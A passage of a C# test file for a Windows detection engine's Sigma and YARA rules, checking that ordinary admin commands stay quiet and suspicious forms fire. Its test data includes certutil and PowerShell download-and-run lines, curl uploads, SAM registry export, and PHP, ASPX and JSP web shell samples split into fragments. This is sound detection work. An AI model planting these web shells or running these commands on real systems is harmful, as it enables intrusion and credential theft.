        ("cmd.exe", @"vssadmin list shadows", "", ""),
        ("explorer.exe", @"C:\Windows\System32\cleanmgr.exe /sageset:1", "", ""),
        ("svchost.exe", @"C:\Windows\System32\defrag.exe -c -h -o", "", ""),
        // daily work of an administrator
        ("cmd.exe", "ipconfig /all", "", ""),
        ("cmd.exe", "whoami /groups", "", ""),
        ("cmd.exe", "net use Z: \\\\server\\share /persistent:yes", "", ""),
        ("cmd.exe", "net user", "", ""),
        ("cmd.exe", "gpupdate /force", "", ""),
        ("cmd.exe", "gpresult /r", "", ""),
        ("cmd.exe", "sfc /scannow", "", ""),
        ("cmd.exe", "chkdsk C: /scan", "", ""),
        ("cmd.exe", "sc query spooler", "", ""),
        ("cmd.exe", "schtasks /query /fo csv", "", ""),
        ("cmd.exe", "netsh wlan show profiles", "", ""),
        ("cmd.exe", "netsh interface ip show config", "", ""),
        ("cmd.exe", "reg query HKLM\\SOFTWARE\\Microsoft /s /f password", "", ""),
        ("cmd.exe", "reg add HKCU\\Software\\App /v x /d 1 /f", "", ""),
        ("cmd.exe", "findstr /s /i error C:\\Logs\\*.log", "", ""),
        ("cmd.exe", "certutil -store my", "", ""),
        ("cmd.exe", "certutil -hashfile C:\\Kit\\setup.exe SHA256", "", ""),
        ("cmd.exe", "cmdkey /add:fileserver /user:dom\\user", "", ""),
        ("cmd.exe", "ssh -i key admin@server", "", ""),
        ("cmd.exe", "curl -s -o out.json https://example.invalid/api", "", ""),
        ("cmd.exe", "mstsc /v:server01 /admin", "", ""),
        ("cmd.exe", "wmic logicaldisk get size,freespace,caption", "", ""),
        ("cmd.exe", "cscript //nologo C:\\Windows\\System32\\slmgr.vbs /xpr", "", ""),
        ("cmd.exe", "cmd /c dism /online /get-features", "", ""),
        ("explorer.exe", "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\inventory.ps1", "", ""),
        // honest activity of agents, jobs, application pools and administrators
        ("sqlservr.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -File C:\Jobs\nightly.ps1", "win_sqlserver_starts_shell.yml", "job care rulează PowerShell (nivel mediu)"),
        ("sqlservr.exe", @"C:\Windows\System32\cmd.exe /c ""\\internet-fs\netstatistics\copy.cmd""", "win_sqlserver_starts_shell.yml", "linia de comandă pornită de SQL Server (nivel mediu)"),
        ("w3wp.exe", @"C:\Windows\System32\net.exe use Z: \\server\share", "", ""),
        ("w3wp.exe", @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /noconfig /fullpaths @""C:\Windows\Temp\x.cmdline""", "", ""),
        ("w3wp.exe", @"C:\Windows\System32\cmd.exe /c net use \\internet\share", "win_webserver_starts_shell.yml", "linia de comandă pornită de serverul web (nivel mediu)"),
        ("svchost.exe", @"C:\Windows\System32\certutil.exe -urlcache http://crl.example.invalid/root.crl delete", "", ""),
        ("explorer.exe", @"""C:\Program Files\7-Zip\7z.exe"" a -mx9 D:\arhiva\luna.7z C:\Docs\raport-p1.docx", "", ""),
        ("explorer.exe", @"""C:\Program Files\WinRAR\WinRAR.exe"" a -ep1 -m5 D:\arhiva\luna.rar C:\Docs", "", ""),
        ("cmd.exe", "quser", "", ""),
        ("cmd.exe", "wmic /node:localhost os get caption", "", ""),
        ("cmd.exe", "cscript C:\\Scripts\\logon.vbs /log:C:\\Windows\\Temp\\logon.log", "", ""),
        ("CcmExec.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -ExecutionPolicy Bypass -File ""C:\Windows\CCM\SystemTemp\a.ps1""", "", ""),
        ("Microsoft.Management.Services.IntuneWindowsAgent.exe", @"C:\Windows\System32\cmd.exe /c C:\Windows\IMECache\x\install.cmd", "", ""),
        // what this application itself runs while collecting and containing
        ("LogAnalyzer.exe", @"C:\Windows\System32\reg.exe save HKLM\SYSTEM C:\Cases\C1\Raw\Registry\SYSTEM /y", "win_reg_save_system.yml", "colectarea de probe a aplicației (nivel scăzut)"),
        ("LogAnalyzer.exe", @"C:\Windows\System32\reg.exe save HKLM\SOFTWARE C:\Cases\C1\Raw\Registry\SOFTWARE /y", "", ""),
        ("LogAnalyzer.exe", @"C:\Windows\System32\reg.exe save HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System C:\Cases\C1\Raw\Registry\uac /y", "", ""),
        ("LogAnalyzer.exe", @"C:\Windows\System32\auditpol.exe /get /category:* /r", "", ""),
        ("LogAnalyzer.exe", @"C:\Windows\System32\bcdedit.exe /enum all /v", "", ""),
        ("LogAnalyzer.exe", @"C:\Windows\System32\netsh.exe advfirewall firewall add rule name=""LA block"" dir=out action=block remoteip=203.0.113.7", "", ""),
        ("powershell.exe", @"vssadmin.exe delete shadows ""/shadow={00000000-0000-0000-0000-000000000000}"" /quiet", "", ""),
        ("powershell.exe", @"wevtutil.exe epl Security C:\t\Security.evtx", "", ""),
        ("LogAnalyzer.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File ""C:\Program Files\LogAnalyzer\Scripts\AuditCollector.ps1""", "", ""),
        ("LogAnalyzer.exe", @"C:\Windows\System32\esentutl.exe /y /vss C:\Windows\appcompat\Programs\Amcache.hve /d C:\Cases\C1\Raw\Amcache.hve", "", ""),
    ];

    /// <summary>The image of a line: its first token (quoted or not), in System32 when it has no folder.</summary>
    private static string ImageOf(string line)
    {
        var first = line.StartsWith('"') ? line[1..line.IndexOf('"', 1)] : line.Split(' ')[0];
        return first.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) ? first : first + ".exe";
    }

    private static bool Fires(string file, string image, string line, string parent) => P(image, line, parent).All(e => Matched([e]).Contains(file));
    private static bool Silent(string file, string image, string line, string parent) => P(image, line, parent).All(e => !Matched([e]).Contains(file));

    [Theory]
    [InlineData("cmd /c WHOAMI")]
    [InlineData("cmd /c \"whoami\"")]
    [InlineData("cmd /cwhoami.exe /all")]
    [InlineData("cmd /c   net    user")]
    [InlineData("cmd /c net1 localgroup administrators")]
    [InlineData("cmd /c \"C:\\Windows\\System32\\net.exe\" group /domain")]
    [InlineData("cmd /c dir&ipconfig>out.txt")]
    public void Recon_words_are_found_however_they_are_written(string line)
    {
        Assert.True(Fires("win_sqlserver_starts_recon.yml", "cmd.exe", line, Sql), line);
        Assert.True(Fires("win_webserver_starts_recon.yml", "cmd.exe", line, Web), line);
    }

    [Theory]
    [InlineData("cmd /c ping internet.example.invalid")]
    [InlineData("cmd /c del C:\\data\\whoami\\a.txt")]
    [InlineData("cmd /c net use Z: \\\\server\\share")]
    [InlineData("cmd /c copy quser-report.txt d:\\")]
    public void A_recon_word_inside_another_word_or_folder_is_not_recon(string line)
    {
        Assert.True(Silent("win_sqlserver_starts_recon.yml", "cmd.exe", line, Sql), line);
        Assert.True(Silent("win_webserver_starts_recon.yml", "cmd.exe", line, Web), line);
    }

    [Theory]
    // finding 3: Windows Update and administrators clearing the CRL cache
    [InlineData("win_certutil_download.yml", "certutil.exe", "certutil -urlcache http://crl.example.invalid/a.crl delete", false)]
    [InlineData("win_certutil_download.yml", "certutil.exe", "CERTUTIL /URLCACHE HTTP://crl.example.invalid/a.crl  DELETE ", false)]
    [InlineData("win_certutil_download.yml", "certutil.exe", "certutil -urlcache -f http://203.0.113.7/delete out.bin", true)]
    // finding 4: only the add command, only a password switch with a value
    [InlineData("win_archive_with_password.yml", "7z.exe", "7z a -pSecret x.7z f", true)]
    [InlineData("win_archive_with_password.yml", "rar.exe", "rar a -hpSecret x.rar f", true)]
    [InlineData("win_archive_with_password.yml", "7z.exe", "\"C:\\Program Files\\7-Zip\\7z.exe\"  A  -mx9 \"-pdoua cuvinte\" x.7z f", true)]
    [InlineData("win_archive_with_password.yml", "rar.exe", "C:\\Program Files\\WinRAR\\rar.exe a -w\"C:\\t dir\" -p\"Secret\" x.rar f", true)]
    [InlineData("win_archive_with_password.yml", "7z.exe", "7z x d.7z -pSecret a b", false)]
    [InlineData("win_archive_with_password.yml", "7z.exe", "7z e d.7z -oC:\\t a -pSecret", false)]
    [InlineData("win_archive_with_password.yml", "rar.exe", "rar A -HPSecret x.rar f", true)]
    [InlineData("win_archive_with_password.yml", "rar.exe", "rar a -p- x.rar f", false)]
    [InlineData("win_archive_with_password.yml", "rar.exe", "rar a -hp x.rar f", false)]
    [InlineData("win_archive_with_password.yml", "7z.exe", "7z a -t7z -mpass=2 out.7z raport-p1.pdf", false)]
    [InlineData("win_archive_with_password.yml", "7z.exe", "7z a out.7z \"anexa -pagini.pdf\"", false)]
    // finding 6: the own station named as localhost
    [InlineData("win_wmi_remote_process_create.yml", "WMIC.exe", "wmic /node:localhost process call create x.exe", false)]
    [InlineData("win_wmi_remote_process_create.yml", "WMIC.exe", "wmic /NODE:\"127.0.0.1\" process call create x.exe", false)]
    [InlineData("win_wmi_remote_process_create.yml", "WMIC.exe", "wmic -node:. process call create x.exe", false)]
    [InlineData("win_wmi_remote_process_create.yml", "WMIC.exe", "wmic /node:localhost,srv process call create x.exe", true)]
    [InlineData("win_wmi_remote_process_create.yml", "WMIC.exe", "wmic /node:127.0.0.10 process call create x.exe", true)]
    [InlineData("win_wmi_process_create.yml", "WMIC.exe", "wmic /node:localhost process call create x.exe", true)]
    [InlineData("win_wmi_process_create.yml", "WMIC.exe", "wmic /node:srv process call create x.exe", false)]
    // finding 7: folder and extension in one token
    [InlineData("win_script_host_download_temp.yml", "cscript.exe", "cscript C:\\Scripts\\logon.vbs /log:C:\\Windows\\Temp\\logon.log", false)]
    [InlineData("win_script_host_download_temp.yml", "wscript.exe", "wscript \"C:\\Temp\\in\" \"C:\\Scripts\\a.js\"", false)]
    [InlineData("win_script_host_download_temp.yml", "wscript.exe", "wscript //b \"C:\\Users\\user\\Downloads\\nota de plata.JSE\"", true)]
    [InlineData("win_script_host_download_temp.yml", "cscript.exe", "cscript C:/Users/user/AppData/Local/Temp/a.wsf", true)]
    public void A_command_line_fires_its_rule_only_for_what_the_rule_names(string file, string image, string line, bool fires) =>
        Assert.True(fires ? Fires(file, image, line, "explorer.exe") : Silent(file, image, line, "explorer.exe"), line);

    [Fact]
    public void The_cloud_copy_title_does_not_claim_a_direction()
    {
        var titles = SigmaRules().Where(r => Path.GetFileName(r.Identity.Source) == "win_cloud_sync_tool_upload.yml").Select(r => r.Title).ToList();
        Assert.All(titles, t => Assert.Contains("între stație și un depozit la distanță", t));
    }

    /// <summary>A command line, or the text of a script, shows what was asked, never what happened: its title may not state a result.</summary>
    [Fact]
    public void A_title_states_what_was_seen_not_a_result()
    {
        string[] results = ["Arhivă creată", "Fișier trimis", "Proces creat", "Urmărire a sesiunii", "Preluarea", "Acces la", "dezactivat", "Listare a", "Transfer de", "Program pornit",
            "folosit pentru", "Căutare", "Scriere în cheile", "Script VBS sau JS rulat", "Comandă atașată", "Comandă cu rezultatul scris", "citește tastele", "descarcă cod", "care execută", "pornește comenzi", "rulează comenzi primite"];
        foreach (var r in Engine.Value.Rules)
            Assert.False(results.Any(w => r.Title.StartsWith(w, StringComparison.OrdinalIgnoreCase) || (char.IsLower(w[0]) && r.Title.Contains(w))), r.Title);
    }

    [Theory]
    [InlineData("win_curl_upload.yml", "curl.exe", "curl -sT a.zip https://example.invalid/u", true)]
    [InlineData("win_curl_upload.yml", "curl.exe", "curl -sF file=@a.zip https://example.invalid/u", true)]
    [InlineData("win_curl_upload.yml", "curl.exe", "curl -sSfT a.zip https://example.invalid/u", true)]
    [InlineData("win_curl_upload.yml", "curl.exe", "curl -st TTYPE=vt100 telnet://h", false)]
    [InlineData("win_curl_upload.yml", "curl.exe", "curl -sf https://example.invalid/a", false)]
    [InlineData("win_reg_save_sam_security.yml", "reg.exe", "reg export HKLM\\SAM s.reg /y", true)]
    [InlineData("win_reg_save_sam_security.yml", "reg.exe", "REG EXPORT \"HKEY_LOCAL_MACHINE\\SECURITY\" s.reg", true)]
    [InlineData("win_reg_save_sam_security.yml", "reg.exe", "reg export HKLM\\SOFTWARE s.reg", false)]
    public void Upload_and_export_forms_that_were_missed(string file, string image, string line, bool fires) =>
        Assert.True(fires ? Fires(file, image, line, "explorer.exe") : Silent(file, image, line, "explorer.exe"), line);

    [Theory]
    [InlineData("win_netsh_wlan_key_clear.yml", "T1016.002")]
    [InlineData("win_sqlserver_starts_shell.yml", "T1059.003")]
    [InlineData("win_reg_save_sam_security.yml", "T1003.002")]
    [InlineData("win_findstr_password_files.yml", "T1552.001")]
    [InlineData("win_gpp_cpassword_search.yml", "T1552.006")]
    [InlineData("ps_keylogger_apis.yml", "T1056.001")]
    public void A_rule_names_its_technique(string file, string technique) =>
        Assert.All(SigmaRules().Where(r => Path.GetFileName(r.Identity.Source) == file), r => Assert.Equal(technique, r.Identity.MitreTechniqueId));

    [Fact]
    public void Every_shipped_expression_finishes_on_a_32_KB_command_line()
    {
        foreach (var unit in new[] { " ", "a ", "\" ", " -a ", " -s", " /node:", "\\Temp\\", "-pa \"", " net  ", "net.exe\" ", "ngrok ", "ngrok", "chisel ", "chisel", "chisel client ", "frpc ", "frpc", "lsass", "C:\\a ", " -O", "\"a\\Downloads\\" })
        {
            var line = "7z.exe " + string.Concat(Enumerable.Repeat(unit, 32 * 1024 / unit.Length));
            foreach (var image in new[] { "7z.exe", "cmd.exe", "curl.exe", "rclone.exe", "wscript.exe", "wmic.exe", "certutil.exe", "reg.exe", "ssh.exe", "InstallUtil.exe" })
            {
                var events = P(image, line, Sql);
                var engine = DetectionEngine.Load(TimeSpan.FromSeconds(1), Shipped);
                engine.Run(events, [], _ => []);
                Assert.True(engine.Timeouts.Count == 0, $"{image} {unit}: {string.Join("; ", engine.Timeouts.Select(t => t.Title))}");
            }
        }
    }

    [Fact]
    public void Ordinary_work_gives_no_high_result_and_every_other_result_is_listed_with_its_reason()
    {
        Assert.True(Ordinary.Length >= 60);
        var levels = Engine.Value.Rules.ToDictionary(r => r.RuleId, r => r.Level);
        var wrong = new List<string>();
        foreach (var (parent, line, allowed, why) in Ordinary)
        {
            var events = P(ImageOf(line), line, parent);
            foreach (var e in events)
                foreach (var id in Ids(e))
                    Assert.False(levels[id] is "high" or "critical", $"high on ordinary work: {id}: {line}");
            var got = Matched(events).Distinct().ToList();
            var expected = allowed.Length == 0 ? [] : new List<string> { allowed };
            if (!got.SequenceEqual(expected)) wrong.Add($"{line} -> [{string.Join(", ", got)}]");
            Assert.True(allowed.Length == 0 || why.Length > 0, line);
        }
        Assert.True(wrong.Count == 0, string.Join("\n", wrong));
    }

    [Fact]
    public void The_applications_own_collection_scripts_logged_as_script_blocks_give_nothing()
    {
        var root = AppendixRoot();
        foreach (var file in new[] { "LogAnalyzer.Dfir.Windows/Acquisition/RemoteCollection.cs", "LogAnalyzer.Response/Scripts/AuditCollector.ps1" })
            Assert.Empty(Ids(Ps(File.ReadAllText(Path.Combine(root, file)))[0]));
    }

    // ------------------------------------------------------------------ files

    /// <summary>Samples are put together at run time, so that neither the sources nor the test assembly hold them in one piece.</summary>
    private static string J(params string[] parts) => string.Join("", parts);

    private sealed record FileCase(string Rule, string[] Yes, string[] No);

    private static readonly FileCase[] Files =
    [
        new("WebShell_PHP_RequestExecution",
            [J("<?", "php ev", "al($_", "POST['c']); ?>"), J("<?", "PHP @sys", "tem ( $_", "GET['x']);"), J("<?", "= shell_", "exec(base64_", "decode($_", "REQUEST['q'])) ?>")],
            [J("<?php $r = $pdo->", "exec($_", "POST['sql']); ?>"), J("<?php system('uptime'); echo $_GET['page']; ?>"), J("<p>Do not call ev", "al($_", "POST) in your code</p>")]),
        new("WebShell_ASPX_RequestExecution",
            [J("<%@ Page Language=\"C#\" %><% var p = new ProcessStart", "Info(\"cm", "d.exe\", \"/c \" + Request[\"c\"]); %>"), J("<%@ Page Language=\"Jscript\"%><% ev", "al(Request.Item[\"z\"],\"unsafe\"); %>")],
            [J("<%@ Page Language=\"C#\" %><% Response.Write(Request[\"name\"]); %>"), J("using System.Diagnostics; var p = new ProcessStart", "Info(\"cm", "d.exe\"); var x = Request[\"c\"];"),
             J("<%@ Page %><% System.Diagnostics.Process.Start(\"notepad.exe\"); var q = Request[\"c\"]; %>")]),
        new("WebShell_JSP_RequestExecution",
            [J("<% Runtime.getRuntime().", "exec(request.getParameter(\"c\")); %>"), J("<%@ page %><% new ProcessBuilder(\"sh\", request.getHeader(\"x\")).start(); %>")],
            [J("<% out.print(request.getParameter(\"name\")); %>"), J("class A { void f() { Runtime.getRuntime().", "exec(\"ls\"); } }"), J("<% new ProcessBuilder(\"uptime\").start(); %>")]),
        new("Script_Download_And_Run_In_Memory",
            [J("IE", "X (New-Object Net.WebClient).Download", "String('http://203.0.113.7/a')"), J("irm https://example.invalid/i.ps1 | ie", "x")],
            [J("Invoke-WebRequest https://example.invalid/a.zip -OutFile a.zip"), J("(New-Object Net.WebClient).Download", "File('https://example.invalid/a','a')"),
             J("$x = Get-Content list.txt | % { $_ } ; # see https://example.invalid about Invoke-Expression")]),
    ];

    [Fact]
    public void Each_file_rule_matches_its_samples_and_stays_silent_on_the_others()
    {
        var rules = Directory.GetFiles(Path.Combine(Shipped, "yara"), "*.yar").Select(f => YaraLite.Parse(File.ReadAllText(f), f)).ToList();
        List<string> Scan(string text) => rules.SelectMany(y => y.Scan(Encoding.UTF8.GetBytes(text))).Select(m => m.Rule.Name).ToList();
        foreach (var f in Files)
        {
            Assert.True(f.Yes.Length >= 1 && f.No.Length >= 2);
            for (int i = 0; i < f.Yes.Length; i++) Assert.True(Scan(f.Yes[i]).Contains(f.Rule), $"{f.Rule}: positive #{i}");
            for (int i = 0; i < f.No.Length; i++) Assert.True(!Scan(f.No[i]).Contains(f.Rule), $"{f.Rule}: negative #{i}");
        }
        var root = AppendixRoot();
        foreach (var file in new[] { "LogAnalyzer.Dfir.Windows/Acquisition/RemoteCollection.cs", "LogAnalyzer.Response/Scripts/AuditCollector.ps1" })
            Assert.Empty(Scan(File.ReadAllText(Path.Combine(root, file))));
    }

    // ------------------------------------------------------------------ speed

    [Fact]
    public void The_whole_pack_runs_over_200000_events_in_seconds()
    {
        var mix = Ordinary.SelectMany(o => P(ImageOf(o.Line), o.Line, o.Parent)).Concat(Ps("Get-ChildItem C:\\ -Recurse | Measure-Object")).ToList();
        var events = Enumerable.Range(0, 200_000).Select(i => mix[i % mix.Count]).ToList();
        var engine = DetectionEngine.Load(Shipped);
        var clock = Stopwatch.StartNew();
        engine.Run(events, [], _ => []);
        clock.Stop();
        output.WriteLine($"200000 events, {engine.Rules.Count} rules: {clock.Elapsed.TotalSeconds:0.0} s");
        Assert.DoesNotContain(engine.LoadErrors, g => g.Reason.Contains("oprit"));
        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(20), $"{clock.Elapsed.TotalSeconds:0.0} s");
    }

    private static string AppendixRoot()
    {
        for (var d = new DirectoryInfo(AppContext.BaseDirectory); d is not null; d = d.Parent)
            if (File.Exists(Path.Combine(d.FullName, "LogAnalyzer.slnx"))) return d.FullName;
        throw new DirectoryNotFoundException("LogAnalyzer.slnx");
    }
}
